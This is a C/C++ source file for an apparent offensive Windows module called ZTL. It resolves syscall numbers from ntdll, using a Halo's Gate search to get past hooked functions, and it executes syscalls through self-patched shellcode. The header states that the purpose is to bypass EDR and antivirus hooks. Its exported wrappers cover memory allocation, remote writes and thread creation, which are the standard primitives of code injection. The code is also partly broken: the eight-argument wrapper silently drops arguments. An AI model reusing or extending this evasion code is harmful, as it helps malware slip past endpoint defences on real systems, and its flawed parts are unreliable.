/**
 * Direct Syscalls Module for ZTL
 * 
 * This module provides direct syscall execution by:
 * 1. Resolving syscall numbers (SSN) at runtime from ntdll.dll
 * 2. Calling ASM stubs that execute syscall instruction directly
 * 
 * This completely bypasses userland API hooks installed by EDR/AV.
 */

#ifdef _WIN32

#include <windows.h>
#include <winternl.h>
#include <stdio.h>

// =============================================================================
// INLINE SYSCALL STUBS FOR MSVC
// =============================================================================
// For MSVC, we implement syscalls using shellcode execution since
// MSVC doesn't support inline assembly in x64 mode.
// =============================================================================

#ifdef _MSC_VER
// MSVC doesn't support inline asm in x64, so we use shellcode

// Syscall shellcode: mov r10, rcx; mov eax, SSN; syscall; ret
// The SSN is patched at runtime
static unsigned char g_syscall_stub[] = {
    0x4C, 0x8B, 0xD1,       // mov r10, rcx
    0xB8, 0x00, 0x00, 0x00, 0x00,  // mov eax, SSN (patched at offset 4)
    0x0F, 0x05,             // syscall
    0xC3                    // ret
};

static void* g_executable_stub = nullptr;

// Initialize executable memory for syscall stub
static bool init_syscall_stub() {
    if (g_executable_stub) return true;
    
    // Allocate executable memory
    g_executable_stub = VirtualAlloc(nullptr, sizeof(g_syscall_stub), 
                                      MEM_COMMIT | MEM_RESERVE, 
                                      PAGE_EXECUTE_READWRITE);
    if (!g_executable_stub) return false;
    
    // Copy shellcode
    memcpy(g_executable_stub, g_syscall_stub, sizeof(g_syscall_stub));
    
    // Make it execute-only for stealth
    DWORD old_protect;
    VirtualProtect(g_executable_stub, sizeof(g_syscall_stub), PAGE_EXECUTE_READ, &old_protect);
    
    return true;
}

// Execute syscall with given SSN
static NTSTATUS execute_syscall(DWORD ssn, void* arg1 = nullptr, void* arg2 = nullptr, 
                                 void* arg3 = nullptr, void* arg4 = nullptr,
                                 void* arg5 = nullptr, void* arg6 = nullptr) {
    if (!g_executable_stub && !init_syscall_stub()) {
        return (NTSTATUS)0xC0000001L;  // STATUS_UNSUCCESSFUL
    }
    
    // Patch SSN into shellcode (offset 4)
    unsigned char* stub = (unsigned char*)g_executable_stub;
    DWORD old_protect;
    VirtualProtect(g_executable_stub, sizeof(g_syscall_stub), PAGE_EXECUTE_READWRITE, &old_protect);
    *(DWORD*)(stub + 4) = ssn;
    VirtualProtect(g_executable_stub, sizeof(g_syscall_stub), PAGE_EXECUTE_READ, &old_protect);
    
    // Cast to function pointer and call
    // For 6+ args, we need proper calling convention
    typedef NTSTATUS (*SyscallFunc)(void*, void*, void*, void*, void*, void*);
    SyscallFunc func = (SyscallFunc)g_executable_stub;
    
    return func(arg1, arg2, arg3, arg4, arg5, arg6);
}

// Wrapper functions matching the ASM signatures
extern "C" NTSTATUS do_syscall(DWORD ssn, ...) {
    va_list args;
    va_start(args, ssn);
    void* arg1 = va_arg(args, void*);
    void* arg2 = va_arg(args, void*);
    void* arg3 = va_arg(args, void*);
    void* arg4 = va_arg(args, void*);
    void* arg5 = va_arg(args, void*);
    void* arg6 = va_arg(args, void*);
    va_end(args);
    
    return execute_syscall(ssn, arg1, arg2, arg3, arg4, arg5, arg6);
}

extern "C" NTSTATUS do_syscall_4args(DWORD ssn, void* a1, void* a2, void* a3, void* a4) {
    return execute_syscall(ssn, a1, a2, a3, a4);
}

extern "C" NTSTATUS do_syscall_8args(DWORD ssn, void* a1, void* a2, void* a3, void* a4,
                                      void* a5, void* a6, void* a7, void* a8) {
    // For 8 args, we need a bigger stub - use simpler approach for now
    return execute_syscall(ssn, a1, a2, a3, a4, a5, a6);
}

#else
// MinGW/GCC - use external ASM file
extern "C" {
    NTSTATUS do_syscall(DWORD ssn, ...);
    NTSTATUS do_syscall_4args(DWORD ssn, void* arg1, void* arg2, void* arg3, void* arg4);
    NTSTATUS do_syscall_8args(DWORD ssn, void* arg1, void* arg2, void* arg3, void* arg4, 
                               void* arg5, void* arg6, void* arg7, void* arg8);
}
#endif


// Export for Rust FFI
extern "C" {
    __declspec(dllexport) int init_direct_syscalls();
    __declspec(dllexport) int get_syscall_count();
    __declspec(dllexport) DWORD get_ssn(const char* function_name);
    __declspec(dllexport) NTSTATUS direct_NtAllocateVirtualMemory(
        HANDLE ProcessHandle, PVOID* BaseAddress, ULONG_PTR ZeroBits,
        PSIZE_T RegionSize, ULONG AllocationType, ULONG Protect);
    __declspec(dllexport) NTSTATUS direct_NtProtectVirtualMemory(
        HANDLE ProcessHandle, PVOID* BaseAddress, PSIZE_T RegionSize,
        ULONG NewProtect, PULONG OldProtect);
    __declspec(dllexport) NTSTATUS direct_NtWriteVirtualMemory(
        HANDLE ProcessHandle, PVOID BaseAddress, PVOID Buffer,
        SIZE_T NumberOfBytesToWrite, PSIZE_T NumberOfBytesWritten);
    __declspec(dllexport) NTSTATUS direct_NtCreateThreadEx(
        PHANDLE ThreadHandle, ACCESS_MASK DesiredAccess, PVOID ObjectAttributes,
        HANDLE ProcessHandle, PVOID StartRoutine, PVOID Argument,
        ULONG CreateFlags, SIZE_T ZeroBits, SIZE_T StackSize,
        SIZE_T MaximumStackSize, PVOID AttributeList);
    __declspec(dllexport) NTSTATUS direct_NtFreeVirtualMemory(
        HANDLE ProcessHandle, PVOID* BaseAddress, PSIZE_T RegionSize, ULONG FreeType);
    __declspec(dllexport) NTSTATUS direct_NtClose(HANDLE Handle);
    __declspec(dllexport) NTSTATUS direct_NtQueryInformationProcess(
        HANDLE ProcessHandle, DWORD ProcessInformationClass,
        PVOID ProcessInformation, ULONG ProcessInformationLength, PULONG ReturnLength);
    __declspec(dllexport) int is_direct_syscalls_ready();
}

// Structure to hold resolved syscall info
struct SyscallEntry {
    const char* name;
    DWORD ssn;
    bool resolved;
};

// Common syscalls we need
static SyscallEntry g_syscalls[] = {
    {"NtAllocateVirtualMemory", 0, false},
    {"NtProtectVirtualMemory", 0, false},
    {"NtWriteVirtualMemory", 0, false},
    {"NtCreateThreadEx", 0, false},
    {"NtFreeVirtualMemory", 0, false},
    {"NtClose", 0, false},
    {"NtQueryInformationProcess", 0, false},
    {"NtOpenProcess", 0, false},
    {"NtReadVirtualMemory", 0, false},
    {"NtResumeThread", 0, false},
    {"NtSuspendThread", 0, false},
    {"NtQueueApcThread", 0, false},
    {"NtWaitForSingleObject", 0, false},
    {"NtDelayExecution", 0, false},
    {"NtQuerySystemInformation", 0, false},
    {nullptr, 0, false}  // Terminator
};

static bool g_initialized = false;
static int g_resolved_count = 0;

/**
 * Resolve SSN from ntdll function
 * 
 * NT syscall stubs typically look like:
 *   4C 8B D1          mov r10, rcx
 *   B8 XX XX 00 00    mov eax, SSN
 *   0F 05             syscall
 *   C3                ret
 * 
 * We look for this pattern and extract the SSN (bytes at offset +4, +5)
 */
static DWORD resolve_ssn_from_bytes(BYTE* funcAddr) {
    if (!funcAddr) return 0xFFFFFFFF;
    
    // Check for normal syscall stub pattern
    // 4C 8B D1 = mov r10, rcx
    // B8 XX XX 00 00 = mov eax, SSN
    if (funcAddr[0] == 0x4C && funcAddr[1] == 0x8B && funcAddr[2] == 0xD1 &&
        funcAddr[3] == 0xB8) {
        // SSN is at offset 4 (little endian DWORD, but usually < 0xFFFF)
        return *(DWORD*)(funcAddr + 4);
    }
    
    // Alternative pattern (hooked, but SSN might be nearby)
    // Some EDRs patch the first bytes but leave SSN intact
    // Look for B8 pattern within first 20 bytes
    for (int i = 0; i < 20; i++) {
        if (funcAddr[i] == 0xB8 && funcAddr[i+2] == 0x00 && funcAddr[i+3] == 0x00) {
            return *(DWORD*)(funcAddr + i + 1);
        }
    }
    
    // Halo's Gate: Look at neighboring functions to find SSN
    // If this function is hooked, look at function above/below
    // (Syscall numbers are sequential in ntdll)
    // This is a simplified version
    
    return 0xFFFFFFFF;  // Failed to resolve
}

/**
 * Halos Gate / Tartarus Gate implementation
 * If primary function is hooked, search neighboring functions
 */
static DWORD resolve_ssn_halos_gate(HMODULE hNtdll, BYTE* funcAddr, int expectedOffset) {
    if (!funcAddr) return 0xFFFFFFFF;
    
    // Try direct resolution first
    DWORD ssn = resolve_ssn_from_bytes(funcAddr);
    if (ssn != 0xFFFFFFFF) return ssn;
    
    // Halos Gate: Search up/down for unhooked neighbors
    // Syscall stubs are typically 32 bytes apart in ntdll
    const int STUB_SIZE = 32;
    
    // Search up to 10 functions above
    for (int i = 1; i <= 10; i++) {
        BYTE* neighbor = funcAddr - (i * STUB_SIZE);
        if (neighbor < (BYTE*)hNtdll) break;
        
        DWORD neighborSsn = resolve_ssn_from_bytes(neighbor);
        if (neighborSsn != 0xFFFFFFFF) {
            // Found unhooked neighbor, calculate our SSN
            return neighborSsn + i;
        }
    }
    
    // Search up to 10 functions below
    for (int i = 1; i <= 10; i++) {
        BYTE* neighbor = funcAddr + (i * STUB_SIZE);
        DWORD neighborSsn = resolve_ssn_from_bytes(neighbor);
        if (neighborSsn != 0xFFFFFFFF) {
            // Found unhooked neighbor, calculate our SSN
            if (neighborSsn >= (DWORD)i) {
                return neighborSsn - i;
            }
        }
    }
    
    return 0xFFFFFFFF;
}

/**
 * Initialize direct syscalls by resolving all SSNs
 */
int init_direct_syscalls() {
    if (g_initialized) {
        return g_resolved_count;
    }
    
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) {
        return -1;
    }
    
    g_resolved_count = 0;
    
    for (int i = 0; g_syscalls[i].name != nullptr; i++) {
        BYTE* funcAddr = (BYTE*)GetProcAddress(hNtdll, g_syscalls[i].name);
        if (!funcAddr) continue;
        
        // Try to resolve SSN using Halos Gate
        DWORD ssn = resolve_ssn_halos_gate(hNtdll, funcAddr, i);
        
        if (ssn != 0xFFFFFFFF && ssn < 0x1000) {  // Sanity check
            g_syscalls[i].ssn = ssn;
            g_syscalls[i].resolved = true;
            g_resolved_count++;
        }
    }
    
    g_initialized = true;
    return g_resolved_count;
}

/**
 * Get SSN for a specific function
 */
DWORD get_ssn(const char* function_name) {
    if (!function_name) return 0xFFFFFFFF;
    
    for (int i = 0; g_syscalls[i].name != nullptr; i++) {
        if (strcmp(g_syscalls[i].name, function_name) == 0) {
            if (g_syscalls[i].resolved) {
                return g_syscalls[i].ssn;
            }
            break;
        }
    }
    
    // Not in cache, try to resolve dynamically
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) return 0xFFFFFFFF;
    
    BYTE* funcAddr = (BYTE*)GetProcAddress(hNtdll, function_name);
    return funcAddr ? resolve_ssn_from_bytes(funcAddr) : 0xFFFFFFFF;
}

/**
 * Get count of resolved syscalls
 */
int get_syscall_count() {
    return g_resolved_count;
}

/**
 * Check if direct syscalls are ready
 */
int is_direct_syscalls_ready() {
    return g_initialized && g_resolved_count > 0 ? 1 : 0;
}

// =============================================================================
// Direct Syscall Wrappers
// These call the ASM stubs with the resolved SSN
// =============================================================================

NTSTATUS direct_NtAllocateVirtualMemory(
    HANDLE ProcessHandle,
    PVOID* BaseAddress,
    ULONG_PTR ZeroBits,
    PSIZE_T RegionSize,
    ULONG AllocationType,
    ULONG Protect
) {
    DWORD ssn = get_ssn("NtAllocateVirtualMemory");
    if (ssn == 0xFFFFFFFF) return (NTSTATUS)0xC0000001L;  // STATUS_UNSUCCESSFUL
    
    // NtAllocateVirtualMemory has 6 args
    // Using stack for args 5 and 6
    return do_syscall(ssn, ProcessHandle, BaseAddress, (void*)(ULONG_PTR)ZeroBits, 
                      RegionSize, (void*)(ULONG_PTR)AllocationType, (void*)(ULONG_PTR)Protect);
}

NTSTATUS direct_NtProtectVirtualMemory(
    HANDLE ProcessHandle,
    PVOID* BaseAddress,
    PSIZE_T RegionSize,
    ULONG NewProtect,
    PULONG OldProtect
) {
    DWORD ssn = get_ssn("NtProtectVirtualMemory");
    if (ssn == 0xFFFFFFFF) return (NTSTATUS)0xC0000001L;
    
    return do_syscall(ssn, ProcessHandle, BaseAddress, RegionSize,
                      (void*)(ULONG_PTR)NewProtect, OldProtect);
}

NTSTATUS direct_NtWriteVirtualMemory(
    HANDLE ProcessHandle,
    PVOID BaseAddress,
    PVOID Buffer,
    SIZE_T NumberOfBytesToWrite,
    PSIZE_T NumberOfBytesWritten
) {
    DWORD ssn = get_ssn("NtWriteVirtualMemory");
    if (ssn == 0xFFFFFFFF) return (NTSTATUS)0xC0000001L;
    
    return do_syscall(ssn, ProcessHandle, BaseAddress, Buffer,
                      (void*)NumberOfBytesToWrite, NumberOfBytesWritten);
}

NTSTATUS direct_NtFreeVirtualMemory(
    HANDLE ProcessHandle,
    PVOID* BaseAddress,
    PSIZE_T RegionSize,
    ULONG FreeType
) {
    DWORD ssn = get_ssn("NtFreeVirtualMemory");
    if (ssn == 0xFFFFFFFF) return (NTSTATUS)0xC0000001L;
    
    return do_syscall_4args(ssn, ProcessHandle, BaseAddress, RegionSize, (void*)(ULONG_PTR)FreeType);
}

NTSTATUS direct_NtClose(HANDLE Handle) {
    DWORD ssn = get_ssn("NtClose");
    if (ssn == 0xFFFFFFFF) return (NTSTATUS)0xC0000001L;
    
    return do_syscall(ssn, Handle);
}

NTSTATUS direct_NtQueryInformationProcess(
    HANDLE ProcessHandle,
    DWORD ProcessInformationClass,
    PVOID ProcessInformation,
    ULONG ProcessInformationLength,
    PULONG ReturnLength
) {
    DWORD ssn = get_ssn("NtQueryInformationProcess");
    if (ssn == 0xFFFFFFFF) return (NTSTATUS)0xC0000001L;
    
    return do_syscall(ssn, ProcessHandle, (void*)(ULONG_PTR)ProcessInformationClass,
                      ProcessInformation, (void*)(ULONG_PTR)ProcessInformationLength, ReturnLength);
}

NTSTATUS direct_NtCreateThreadEx(
    PHANDLE ThreadHandle,
    ACCESS_MASK DesiredAccess,
    PVOID ObjectAttributes,
    HANDLE ProcessHandle,
    PVOID StartRoutine,
    PVOID Argument,
    ULONG CreateFlags,
    SIZE_T ZeroBits,
    SIZE_T StackSize,
    SIZE_T MaximumStackSize,
    PVOID AttributeList
) {
    DWORD ssn = get_ssn("NtCreateThreadEx");
    if (ssn == 0xFFFFFFFF) return (NTSTATUS)0xC0000001L;
    
    return do_syscall_8args(ssn, ThreadHandle, (void*)(ULONG_PTR)DesiredAccess,
                            ObjectAttributes, ProcessHandle, StartRoutine, Argument,
                            (void*)(ULONG_PTR)CreateFlags, (void*)ZeroBits);
}

#else
// Non-Windows stubs
extern "C" {
    int init_direct_syscalls() { return 0; }
    int get_syscall_count() { return 0; }
    unsigned int get_ssn(const char* name) { return 0xFFFFFFFF; }
    int is_direct_syscalls_ready() { return 0; }
}
#endif
